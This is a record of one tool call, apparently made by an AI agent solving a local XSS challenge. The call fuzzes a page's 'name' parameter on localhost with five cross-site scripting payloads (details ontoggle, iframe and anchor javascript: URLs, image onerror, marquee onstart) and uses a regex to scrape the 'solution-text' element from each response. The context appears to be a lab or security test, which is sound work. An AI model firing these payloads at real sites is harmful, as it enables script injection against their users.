# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":6,"query":{"name":"{{params(payload)}}"},"regexp-match":"solution-text'\u003e([^\u003c]{0,200})","url":"http://127.0.0.1:32816/page","variables":{"payload":["\u003cdetails open ontoggle=alert('XSS')\u003e","\u003ciframe src=javascript:alert('XSS')\u003e","\u003cimage src=x onerror=alert('XSS')\u003e","\u003ca href=javascript:alert('XSS')\u003eclick","\u003cmarquee onstart=alert('XSS')\u003ex","test123"]}},"identifier":"xss_payload_matrix2"}
```

